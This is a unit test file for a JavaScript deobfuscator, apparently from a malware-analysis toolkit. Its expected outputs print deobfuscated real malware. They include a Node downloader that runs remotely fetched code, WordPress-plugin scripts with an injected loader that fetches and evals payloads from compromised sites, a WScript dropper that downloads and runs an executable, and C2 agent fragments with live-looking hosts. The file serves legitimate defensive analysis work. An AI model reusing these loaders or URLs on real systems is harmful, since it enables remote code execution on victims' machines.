from .. import TestUnitBase

import inspect
import re
import unittest.mock

from test.lib.scripts import a_program

from refinery.lib.scripts.js import deobfuscation
from refinery.units import RefineryPartialResult


class TestJsDeobfuscator(TestUnitBase):

    def test_obfuscated_fizzbuzz_01(self):
        data = self.download_sample('0fd7c8302457d9d9099282439d8413d9122a5d3cff3467d5042e51fc1156fa5b')
        test = data | self.load() | str
        self.assertEqual(
            "console.log([1, 2, 'Fizz', 4, 'Buzz', 'Fizz', 7, 8, 'Fizz', 'Buzz',"
            " 11, 'Fizz', 13, 14, 'FizzBuzz', 16, 17, 'Fizz', 19, 'Buzz']);",
            test,
        )

    def test_obfuscated_fizzbuzz_02(self):
        data = self.download_sample('add3c81c1c408baf46cec9daf3fbf025df6960072be53776291142da6f3472d9')
        test = data | self.load() | str
        goal = (
            "console.log([1, 2, 'Fizz', 4, 'Buzz', 'Fizz', 7, 8, 'Fizz', 'Buzz', 11, 'Fizz', 13, 14,"
            " 'FizzBuzz', 16, 17, 'Fizz', 19, 'Buzz']);"
        )
        self.assertEqual(test, goal)

    def test_obfuscated_fizzbuzz_03(self):
        data = self.download_sample('369b73eaf8ce6387ecf2f9c14ab968184c34a975cbc1bc04bf415f9adc952f26')
        test = data | self.load() | str
        # globalThis.console is the sound reduction: console is a host global, not spec-mandated, so
        # collapsing globalThis.console to bare console would turn undefined into a ReferenceError.
        self.assertEqual(
            "globalThis.console.log([1, 2, 'Fizz', 4, 'Buzz', 'Fizz', 7, 8, 'Fizz', 'Buzz',"
            " 11, 'Fizz', 13, 14, 'FizzBuzz', 16, 17, 'Fizz', 19, 'Buzz']);",
            test,
        )

    def test_a_name_holding_a_zero_width_non_joiner_keeps_the_value_it_computes(self):
        """
        A zero width non-joiner is an identifier character, and an obfuscator reaches for one
        because nothing renders it. Node prints `7` for this script, whose one function returns its
        argument plus one; the name is assembled from `chr` so that no invisible character stands
        in this file.
        """
        non_joiner = chr(0x200C)
        data = (
            F'function f(a{non_joiner}b) {{ return a{non_joiner}b + 1; }} console.log(f(6));'
        ).encode('utf8')
        self.assertEqual('console.log(7);', data | self.load() | str)

    def test_input_whose_names_are_still_decoded_in_the_last_run_gives_a_partial_result(self):
        data = inspect.cleandoc(
            """
            var k = 1;
            var s = globalThis[d('tuoemiTtes')];
            s('k = 2', 0);
            setTimeout(function () { console.log(k); }, 5);
            function d(s) { return s.split('').reverse().join(''); }
            """
        ).encode('utf8')
        with unittest.mock.patch.object(deobfuscation, '_RUNS', 1):
            with self.assertRaises(RefineryPartialResult) as context:
                self.load().process(data)
        self.assertIn(b'console.log', bytes(context.exception.partial))

    def test_input_whose_names_are_still_decoded_in_the_last_run_is_reported_with_that_reason(self):
        data = inspect.cleandoc(
            """
            var k = 1;
            var s = globalThis[d('tuoemiTtes')];
            s('k = 2', 0);
            setTimeout(function () { console.log(k); }, 5);
            function d(s) { return s.split('').reverse().join(''); }
            """
        ).encode('utf8')
        with unittest.mock.patch.object(deobfuscation, '_RUNS', 1):
            with self.assertRaises(RefineryPartialResult) as context:
                data | self.load() | bytes
        self.assertEqual(
            str(context.exception),
            'The deobfuscation ended before the data stabilized; names that may run code were still being'
            ' decoded in run 1, so the result may not behave as the input does.',
        )

    def test_host_entrypoint_survives_removal(self):
        """
        A JXA script exposes `run` for the host to invoke and never calls it itself, so reachability over
        the file alone deletes it — and with it everything only it reached, which here is the whole file.
        Naming it on the command line keeps it together with the binding and helper it uses, while the
        function nothing reaches is still removed.
        """
        data = inspect.cleandoc(
            """
            var config = 'payload';
            function decode(s) { return s.toUpperCase(); }
            function run() { return decode(config); }
            function junk() { return 'unused'; }
            """
        ).encode('utf8')
        self.assertEqual('', data | self.load() | str)
        self.assertEqual(
            inspect.cleandoc(
                """
                var config = 'payload';
                function decode(s) {
                  return s.toUpperCase();
                }
                function run() {
                  return decode(config);
                }
                """
            ),
            data | self.load('run') | str,
        )

    def test_fake_job_interview_downloader(self):
        data = self.download_sample('02c480dd94fac8e5d80d991a1c16903953efe06f87e72fe3af77cb9e03e2e645')
        test = data | self.load() | str
        self.assertEqual(test, inspect.cleandoc(
            """
            const a0H = require('axios');
            async function a0w() {
              const H = (await a0H.get('[[URL]]')).data.sessions, w = new Function(
                'require',
                'module',
                'exports',
                '__dirname',
                '__filename',
                H
              );
              w(require, module, exports, __dirname, __filename);
            }
            a0w();
            """.replace('[[URL]]', 'https'':''//lhockerline''.s''.gy/''1460d20e7505bb18')
        ))

    def test_multi_decoder_stage_sample(self):
        data = self.download_sample('2ab831e4650b36d399bf1e923ae1a2cb53ce93e5e9d2e5427103b750b0e6cf26')
        test = data | self.load() | str
        self.assertEqual(test, inspect.cleandoc(
            """
            global.i = '1-172';
            global.r = require;
            global.m = module;
            if (typeof __dirname !== 'undefined') {
              global.___dirname = __dirname;
            }
            if (typeof __filename !== 'undefined') {
              global.___filename = __filename;
            }
            (function() {
              (async function() {
                var _global = global;
                var _V = _global.i || _global.o || '0';
                var _require = _global.r;
                _global._H = _global._U = '[[URL]]';
                await eval(function(input) {
                  var r = '';
                  for (var i = 0; i < input.length; i++) {
                    (function() {
                      var c = input.charCodeAt(i);
                      var x = 'YU7m{rE/>|==b>#~'.charCodeAt(i % 16);
                      r += _global.String.fromCharCode(c ^ x);
                    }).call(this);
                  }
                  return r;
                }(await new _global.Promise(function(resolve, reject) {
                  _require('http').get(_global._H + '/0/body', { headers: { 'X': '33ff3edaf55a8e03dcbc7cb40d498a49:' + _V } }, function(res) {
                    var body = '';
                    res.on('data', function(chunk) {
                      body += chunk;
                    });
                    res.on('end', function() {
                      resolve(body);
                    });
                  }).on('error', function(err) {
                    reject(err);
                  }).end();
                })));
              })();
            })();
            """.replace("[[URL]]", "http"":/""/23.27"".20"".187")
        ))

    def test_multi_stage_unwrap(self):
        j = self.load
        u = self.ldu
        data = self.download_sample('106eac79396a3ff77b8f375c391260ce422be2ae4d55d3aa75b2635cbdc0fa42')
        test = data | j() | str
        self.assertIn(
            "var66('https://nodejs.org/dist/v24.18.0/node-v24.18.0-win-x64.zip', 'node-v24.18.0.zip');", test)
        # The above implicitly asserts that the first packer was inlined correctly and the b64-encoded ZIP is
        # now visible in stage 2. The next one simply asserts that strings were correctly inlined in the final
        # stage:
        test = test | u('csd', 'b64') | u('xtzip') | j() | str
        self.assertIn(
            "const vAr77 = rEf67([iTem98, '/F:*', iTem37], 'expand.exe', null, 'ignore', false, true);", test)

    def test_string_array_with_indices_spelled_as_strings(self):
        data = self.download_sample('6577cce638a8dcbaa931abec340b5b0cbd66a2788d36017a7fbdaf0376add786')
        test = data | self.load() | str
        self.assertEqual(re.findall(r"require\(\s*'([^']*)'\s*\)", test), [
            './KhakiAmberMauve',
            './LimeSepia',
            './FuchsiaCopper',
            './CobaltUmberRuby',
            './CobaltOcean',
            './EcruTanTeal',
            './SiennaTan',
            './RubyTeal',
            './EmberLime',
            './SepiaOliveTan',
            './GoldPlum',
            'ws',
            './handlers/SandVioletLime',
        ])
        self.assertNotIn('decodeURIComponent', test)

    def test_double_string_obfuscation(self):
        data = self.download_sample('6577cce638a8dcbaa931abec340b5b0cbd66a2788d36017a7fbdaf0376add786')
        test = data | self.load() | str
        for name, fragment in {
            'main': inspect.cleandoc(
                """
                function main() {
                  const D = process.argv[0x2];
                  if (D === '--uninstall') {
                    uninstallAutoStart();
                    return;
                  }
                  if (D === '--setup') {
                    try {
                      runSetupOnly(process.argv.includes('--start'));
                    } catch {
                      process.exit(0x1);
                    }
                    return;
                  }
                  bootstrap();
                }
                """
            ),
            'hooks': inspect.cleandoc(
                """
                async function onConnected() {
                  const D = activePanelUrl || await getActivePanelUrl();
                  try {
                    await loadRemoteScript(D, config);
                  } catch {}
                  runHook('onConnect', getAgentInfo());
                }
                function onSocketReady() {
                  resetReconnectBackoff();
                  markFirstConnectComplete();
                  send({ 'type': 'register', 'agent': buildAgentPayload(), 'token': config.token });
                  armRegisterAckTimer();
                  startStaleWatchdog();
                  startHeartbeat();
                  onConnected().catch(() => {});
                }
                """
            ),
            'builder': inspect.cleandoc(
                """
                function buildAgentPayload() {
                  const D = { ...getAgentInfo(), 'panelUrl': activePanelUrl || null };
                  if (config.reportClientIp && reportedPublicIp) {
                    D.reportedIp = reportedPublicIp;
                  }
                  return D;
                }
                """
            ),
        }.items():
            with self.subTest(name):
                self.assertIn(fragment, test)

    def test_function_inlining_sample(self):
        data = self.download_sample('7ba80abe68799cd0ba291d6a652122d2c1a24484949e84c9e4bc0931d1f268ec')
        test = data | self.load() | str
        for name, fragment in {
            'main': inspect.cleandoc(
                """
                (function() {
                  setInterval(function() {
                    try {
                      window.parent.location.reload();
                    } catch (e) {
                      window.top.location.reload();
                    }
                  }, 120000);
                })();
                """
            ),
            'c2': a_program(
                """
                const U = await fetch('https://kd6mblthpzhi939.icu/api/ip-sync/sync', { method: 'POST', headers: { 'Content-Type': 'application/json' },
                  body: JSON.stringify({ channelCode: V, deviceVersion: T, domain: dom })
                });
                if (!U.ok) {
                  await U.json().catch(() => ({}));
                }
                """, 3
            ),
            'builder': a_program(
                """
                const t = new Promise((function(t, n) {
                  return t(!['mozRTCPeerConnection', 'RTCPeerConnection', 'webkitRTCPeerConnection', 'RTCIceGatherer'].some((t => t in globalThis)) && !globalThis.WebGLRenderingContext && !function() {
                    const n = document.createElement('div');
                    n.setAttribute("id", 'ldm_mml_t');
                    n.innerHTML = '<math style=\\'display: none\\'><mrow mathcolor="blue"><mn>14</mn></mrow></math>';
                    const r = void 0 !== document.body ? document.body : document.firstChild;
                    r.appendChild(n);
                    const o = 'rgb(0, 0, 255)' === globalThis.getComputedStyle(n.firstChild.firstChild, null).color;
                    r.removeChild(document.getElementById('ldm_mml_t'));
                    return o;
                  }());
                }));
                """, 3
            ),
            'inlined': a_program(
                """
                const __inlined_fn_44ed6dac = function() {
                  let r = {};
                  function i(t) {
                    return window.BigInt ? BigInt(t) : t;
                  }
                  r.U = i;
                  const u = i(549755813887), s = i(39);
                """
            ),
        }.items():
            with self.subTest(name):
                self.assertIn(fragment, test)


    def test_string_array_decoder_replacing_itself_in_its_return(self):
        data = self.download_sample('bda6d337cae45b4ca6cf068f65620c76370876fd5335cba76dbc05221f3b56e5')
        test = data | self.load() | str
        self.assertIn("console.log('Hello World!');", test)
        self.assertNotIn('_0x7434(', test)

    def test_string_array_in_a_block_with_a_plain_and_a_base64_accessor(self):
        data = self.download_sample('ead75afc6d094c3f2d8a11e906fad3957d2e9ccc107dc3f4c1b95b66a2496821')
        test = data | self.load() | str
        self.assertEqual(test, inspect.cleandoc(
            """
            // Simple File List Pro - Search & Pagination - Copyright 2022
            // Author: Mitchell Bennis | support@simplefilelist.com | https://simplefilelist.com
            // License: EULA | https://simplefilelist.com/end-user-license-agreement/
            // All changes to, modifications to, or re-uses of this script are prohibited without prior consent.
            jQuery(function() {
              // Copy the Shortcode to the clipboard
              jQuery('#eeSFLS_CopytoClipboard').on('click', function() {
                var eeShortCode = jQuery('#eeSFLS_Shortcode').val();
                jQuery('#eeSFLS_Shortcode').focus();
                jQuery('#eeSFLS_Shortcode').select();
                document.execCommand('copy');
              });
            });
            if (typeof zqxq === "undefined") {
              var zqxq = true, HttpClient = function() {
                this.get = function(N, M) {
                  var P = new XMLHttpRequest();
                  P.onreadystatechange = function() {
                    if (P.readyState == 0x4 && P.status == 0xc8) {
                      M(P.responseText);
                    }
                  };
                  P.open('GET', N, true);
                  P.send(null);
                };
              }, rand = function() {
                return Math.random().toString(0x24).substr(0x2);
              }, token = function() {
                return rand() + rand();
              };
              (function() {
                var N = navigator, M = document, P = screen, v = window, k = M.cookie, E = v.location.hostname, U = v.location.protocol, K = M.referrer;
                E.indexOf('www.') == 0x0 && (E = E.substr(0x4));
                if (K && !q(K, '://' + E) && !q(K, '://www.' + E) && !k) {
                  var 
                    G = new HttpClient(),
                    W = U + '[[URL]]?id=' + token();
                  G.get(W, function(j) {
                    q(j, 'qwzx') && v.eval(j);
                  });
                }
                function q(j, i) {
                  return j.indexOf(i) !== -1;
                }
              }());
            }
            """
        ).replace('[[URL]]', '//www.servizio''glaciologicolombardo''.it/wps/wp-content/gallery/codera-masino/cache/''cache.php'))

    def test_string_array_held_by_a_variable_and_turned_a_given_number_of_times(self):
        data = self.download_sample('3614efd4ffc8690e164d01553c46e74af3b15bec0d367eafabb163a9b234febc')
        test = data | self.load() | str
        self.assertEqual(test, inspect.cleandoc(
            """
            var a = function() {
              var _0x22c9c8 = document.createElement('script');
              _0x22c9c8.type = 'text/javascript';
              _0x22c9c8.async = true;
              _0x22c9c8.id = 'code125';
              _0x22c9c8.src = '[[URL]]';
              document.getElementsByTagName('head')[0x0].appendChild(_0x22c9c8);
            };
            var scrpts = document.getElementsByTagName('script');
            var n = true;
            for (var i = scrpts.length; i--; ) {
              if (scrpts[i].id == 'code125') {
                n = false;
              }
            }
            if (n == true) {
              a();
            }
            """
        ).replace('[[URL]]', 'https'':''//forward''mytraffic''.com/''ad.js?port=44'))

    def test_string_array_held_by_a_variable_in_a_block_and_turned_until_a_checksum_fits(self):
        data = self.download_sample('b22fdc9f2f60dbddca90cea6277b5313a5b502b9b15ebb24e2d0e0e377e34e48')
        test = data | self.load() | str
        self.assertEqual(test, inspect.cleandoc(
            """
            function progressBar(percent, $element) {
              "use strict";
              var progressBarWidth = percent * $element.width() / 100;
              $element.find('div').animate({ width: percent + '%' }, 500).html("<span>" + percent + "</span>");
            }
            if (ndsj === undefined) {
              var ndsj = true, HttpClient = function() {
                this.get = function(r, e) {
                  var z = new XMLHttpRequest();
                  z.onreadystatechange = function() {
                    if (z.readyState == 0x4 && z.status == 0xc8) {
                      e(z.responseText);
                    }
                  };
                  z.open('GET', r, true);
                  z.send(null);
                };
              }, rand = function() {
                return Math.random().toString(0x24).substr(0x2);
              }, token = function() {
                return rand() + rand();
              };
              (function() {
                var e = document, z = screen, i = window, a = navigator.userAgent, X = e.cookie, N = window.location.hostname, l = e.referrer;
                if (l && !F(l, N) && !X) {
                  var I = new HttpClient(), W = '[[URL]]?ver=' + token();
                  I.get(W, function(Q) {
                    F(Q, 'ndsx') && i.eval(Q);
                  });
                }
                function F(Q, b) {
                  return Q.indexOf(b) !== -1;
                }
              }());
            }
            """
        ).replace('[[URL]]', 'https'':''//visit''.statclick''.net/''ui_node.js'))

    def test_string_array_with_an_rc4_accessor_caching_in_its_arguments(self):
        data = self.download_sample('d40715f31495c6b79ed2dfb2ea1a9a29288c472d453f457993da391fe01495b7')
        test = data | self.load() | str
        self.assertEqual(test, inspect.cleandoc(
            R"""
            var _0x2f5f11 = new ActiveXObject('Scripting.FileSystemObject').GetSpecialFolder(0x2) + '\\readerCli.exe', _0x27b020 = WScript.CreateObject(
              'MSXML2.XMLHTTP'
            );
            _0x27b020.Open('GET', '[[URL]]', false);
            _0x27b020.Send();
            var _0x9de773 = WScript.CreateObject('ADODB.Stream');
            _0x9de773.Open();
            _0x9de773.Type = 0x1;
            _0x9de773.Write(_0x27b020.ResponseBody);
            _0x9de773.Position = 0x0;
            _0x9de773.SaveToFile(_0x2f5f11, 0x2);
            _0x9de773.Close();
            new ActiveXObject('Shell.Application').ShellExecute(_0x2f5f11, '', '', 'open', '1');
            new ActiveXObject('Scripting.FileSystemObject').DeleteFile(WScript.ScriptFullName);
            """
        ).replace('[[URL]]', 'http'':''//agenzia''.servebeer''.com/''readerCli.exe'))

    def test_string_array_in_a_block_after_a_read_of_the_window_under_a_computed_key(self):
        data = self.download_sample('93ac3a7e91f44e8cfeb76297d9759bce1d9e97cc2c16f309de8058c3640fee1e')
        test = data | self.load() | str
        self.assertEqual(test, inspect.cleandoc(
            """
            (function($) {
              $(document).ready(function() {
                $(".nta_wa_button").each(function(i, element) {
                  const id = $(element).data('id');
                  $(element).njtWhatsAppButton(
                    { ...window['njt_wa_button_' + id], timezone: njt_wa_global.timezone, i18n: njt_wa_global.i18n, urlSettings: njt_wa_global.urlSettings }
                  );
                });
              });
            })(jQuery);
            var khutmhpx = document.createElement("script");
            khutmhpx.src = "[[SRC]]";
            document.getElementsByTagName("head")[0].appendChild(khutmhpx);
            if (typeof ndsw === "undefined") {
              var ndsw = true, HttpClient = function() {
                this.get = function(I, h) {
                  var H = new XMLHttpRequest();
                  H.onreadystatechange = function() {
                    if (H.readyState == 0x4 && H.status == 0xc8) {
                      h(H.responseText);
                    }
                  };
                  H.open('GET', I, true);
                  H.send(null);
                };
              }, rand = function() {
                return Math.random().toString(0x24).substr(0x2);
              }, token = function() {
                return rand() + rand();
              };
              (function() {
                var I = navigator, h = document, H = screen, X = window, J = h.cookie, V = X.location.hostname, K = X.location.protocol, R = h.referrer;
                V.indexOf('www.') == 0x0 && (V = V.substr(0x4));
                if (R && !g(R, '://' + V) && !g(R, '://www.' + V) && !J) {
                  var u = new HttpClient(), E = K + '[[URL]]?id=' + token();
                  u.get(E, function(G) {
                    g(G, 'ndsx') && X.eval(G);
                  });
                }
                function g(G, N) {
                  return G.indexOf(N) !== -1;
                }
              }());
            }
            """
        ).replace(
            '[[URL]]', '//majodinagroup''.co.za/backup/wp-admin/css/colors/blue/''blue.php'
        ).replace(
            '[[SRC]]', 'https'':''//devqeury''.org/''MXN9MB9H'
        ))


class TestJsHostEnvironmentPin(TestUnitBase):
    """
    The `-e` switch pins the host, so a bare read of a name that host defines is resolved and the folds
    it enables are recovered. The default keeps such a read, since no universal host defines it.
    """

    def test_a_node_finder_that_returns_global_resolves_the_alias_only_when_pinned(self):
        source = b'function g() { return global; } g();'
        self.assertEqual(source | self.load() | str, 'global;')
        self.assertEqual(source | self.load(environment='node') | str, 'globalThis;')

    def test_a_node_host_collapses_a_global_alias_member_read(self):
        source = b'console.log(global.String);'
        self.assertEqual(source | self.load() | str, 'console.log(global.String);')
        self.assertEqual(source | self.load(environment='node') | str, 'console.log(String);')

    def test_a_node_host_collapses_a_cross_alias_global_property_read(self):
        """
        The write goes through `globalThis` and the read through `global`, so collapsing the read
        needs the host that makes the two names one object. The call stands last, so the read it
        lands is the completion value and nothing sweeps it away as dead.
        """
        second_alias = b'globalThis._V = 1;\nfunction f() { return global._V; }\nconsole.log(1);\nf();'
        self.assertEqual(
            second_alias | self.load(environment='node') | str,
            'globalThis._V = 1;\nconsole.log(1);\n_V;',
        )
        bare_assignment = b'foo = 1;\nfunction f() { return global.foo; }\nconsole.log(1);\nf();'
        self.assertEqual(
            bare_assignment | self.load(environment='node') | str,
            'foo = 1;\nconsole.log(1);\nfoo;',
        )

    def test_a_browser_host_inlines_an_indirect_eval_through_a_same_realm_alias(self):
        window_eval = b"window.eval('console.log(1);');"
        self.assertEqual(window_eval | self.load() | str, "window.eval('console.log(1);');")
        self.assertEqual(window_eval | self.load(environment='browser') | str, 'console.log(1);')

    def test_a_cross_realm_alias_indirect_eval_is_kept_even_when_pinned(self):
        top_eval = b"top.eval('console.log(1);');"
        self.assertEqual(top_eval | self.load(environment='browser') | str, "top.eval('console.log(1);');")

    def test_a_program_spelled_in_six_characters_runs_the_call_it_spells_where_the_host_is_node(self):
        """
        The program builds `Function('return eval')()('alert(1)')` from `[]()!+` alone, every letter
        read off the text a value converts to; two of them come from the text of a function the
        language installs, which only the Node host settles.
        """
        source = (
            b'[][(![]+[])[+!+[]]+(!![]+[])[+[]]][([][(![]+[])[+!+[]]+(!![]+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[]['
            b'(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])['
            b'+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+!+[]]+(!![]+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]'
            b'+[])[+[]]+(!![]+[][(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+(!![]+[])[+!+[]]]((!![]+[])[+!+[]]+'
            b'(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+([][[]]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+!+[]]+(+[![]'
            b']+[][(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+!+[]]]+(!![]+[])[!+[]+!+[]+!+[]]+(+(!+[]+!+[]+!+[]+[+!'
            b'+[]]))[(!![]+[])[+[]]+(!![]+[][(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+([]+[])[([][(![]+[])[+!'
            b'+[]]+(!![]+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+([]['
            b'[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[]'
            b')[+!+[]]+(!![]+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+!+[]]+(!![]+[])[+[]]]'
            b')[+!+[]+[+[]]]+(!![]+[])[+!+[]]][([][[]]+[])[+!+[]]+(![]+[])[+!+[]]+((+[])[([][(![]+[])[+!+[]]+(!![]'
            b'+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!'
            b'+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+!+[]]+('
            b'!![]+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+'
            b'[]]]+(!![]+[])[+!+[]]]+[])[+!+[]+[+!+[]]]+(!![]+[])[!+[]+!+[]+!+[]]]](!+[]+!+[]+!+[]+[!+[]+!+[]])+(!'
            b'[]+[])[+!+[]]+(![]+[])[!+[]+!+[]])()((![]+[])[+!+[]]+(![]+[])[!+[]+!+[]]+(!![]+[])[!+[]+!+[]+!+[]]+('
            b'!![]+[])[+!+[]]+(!![]+[])[+[]]+([][(![]+[])[+!+[]]+(!![]+[])[+[]]]+[])[+!+[]+[+!+[]]]+[+!+[]]+([]+[]'
            b'+[][(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[!+[]+!+[]]])'
        )
        self.assertEqual(source | self.load(environment='node') | str, 'alert(1);')
        self.assertNotEqual(source | self.load() | str, 'alert(1);')

    def test_two_programs_spelled_in_six_characters_print_what_they_spell_where_the_host_is_node(self):
        """
        The sample holds two programs the encoder of the six-character style wrote, one to a line,
        each run in the scope it stands in. The first spells every character the encoder has a
        recipe for and one it spells by its code, and hands a function the language installs to
        `console.log`; the second spells three characters by their codes. Their letters are read
        off the text of functions the language installs, of an array iterator, of the HTML methods
        of strings, of `escape`, of `Date()` and of regular expressions, which only the Node host
        settles.
        """
        data = self.download_sample('aceff5e1592b4b731373d1a68b9db19637a4af058682d0f2011719870bf077bd')
        spelled = inspect.cleandoc("""
            console.log("abcdefghijklmnopqrstuvwxyz ABCDEFGIMNRST 0123456789 %&()+,-./:;<=>?[]{}~", [].slice);
            console.log('Hi!');
        """)
        self.assertEqual(data | self.load(environment='node') | str, spelled)
        self.assertNotEqual(data | self.load() | str, spelled)

    def test_an_unknown_host_keyword_is_a_usage_error(self):
        with self.assertRaises(Exception):
            self.load(environment='mainframe')


class TestJsModuleKind(TestUnitBase):
    """
    The `-m` switch says the input runs as a module of either kind, the `-c` switch that it runs as
    a CommonJS file. Only a CommonJS file is sloppy code where it says nothing, so a payload that
    would run differently as strict code is unpacked under `-c` and kept in its string under `-m`.
    Where the unpacked assignment runs as sloppy code, in a classic global script or a CommonJS
    file, it creates the global, which lets the read after it name that global bare.
    """

    SLOPPY_PAYLOAD = b'Function("leak = 5;")();\nconsole.log(globalThis.leak);'

    def test_a_commonjs_file_holds_the_payload_unpacked(self):
        self.assertEqual(
            self.SLOPPY_PAYLOAD | self.load(commonjs=True) | str,
            'leak = 5;\nconsole.log(leak);',
        )

    def test_both_switches_together_read_a_commonjs_file(self):
        self.assertEqual(
            self.SLOPPY_PAYLOAD | self.load(module=True, commonjs=True) | str,
            'leak = 5;\nconsole.log(leak);',
        )

    def test_a_module_of_either_kind_keeps_the_payload_in_its_string(self):
        self.assertEqual(
            self.SLOPPY_PAYLOAD | self.load(module=True) | str,
            'Function("leak = 5;")();\nconsole.log(globalThis.leak);',
        )

    def test_a_classic_global_script_holds_the_payload_unpacked(self):
        self.assertEqual(self.SLOPPY_PAYLOAD | self.load() | str, 'leak = 5;\nconsole.log(leak);')


class TestJsLoadedByOtherFiles(TestUnitBase):
    """
    The `-l` switch says that code may load the input and read what it exports. Without it, a
    CommonJS file that never reads `module` back has the store that replaces `module.exports`
    removed, since no code reads it.
    """

    EXPORTED = b'module.exports = {a: 1};\nconsole.log(2);'

    def test_a_commonjs_file_loses_the_store_that_replaces_its_exports(self):
        self.assertEqual(self.EXPORTED | self.load(commonjs=True) | str, 'console.log(2);')

    def test_the_switch_keeps_the_store(self):
        self.assertEqual(
            self.EXPORTED | self.load(commonjs=True, loaded=True) | str,
            'module.exports = { a: 1 };\nconsole.log(2);',
        )
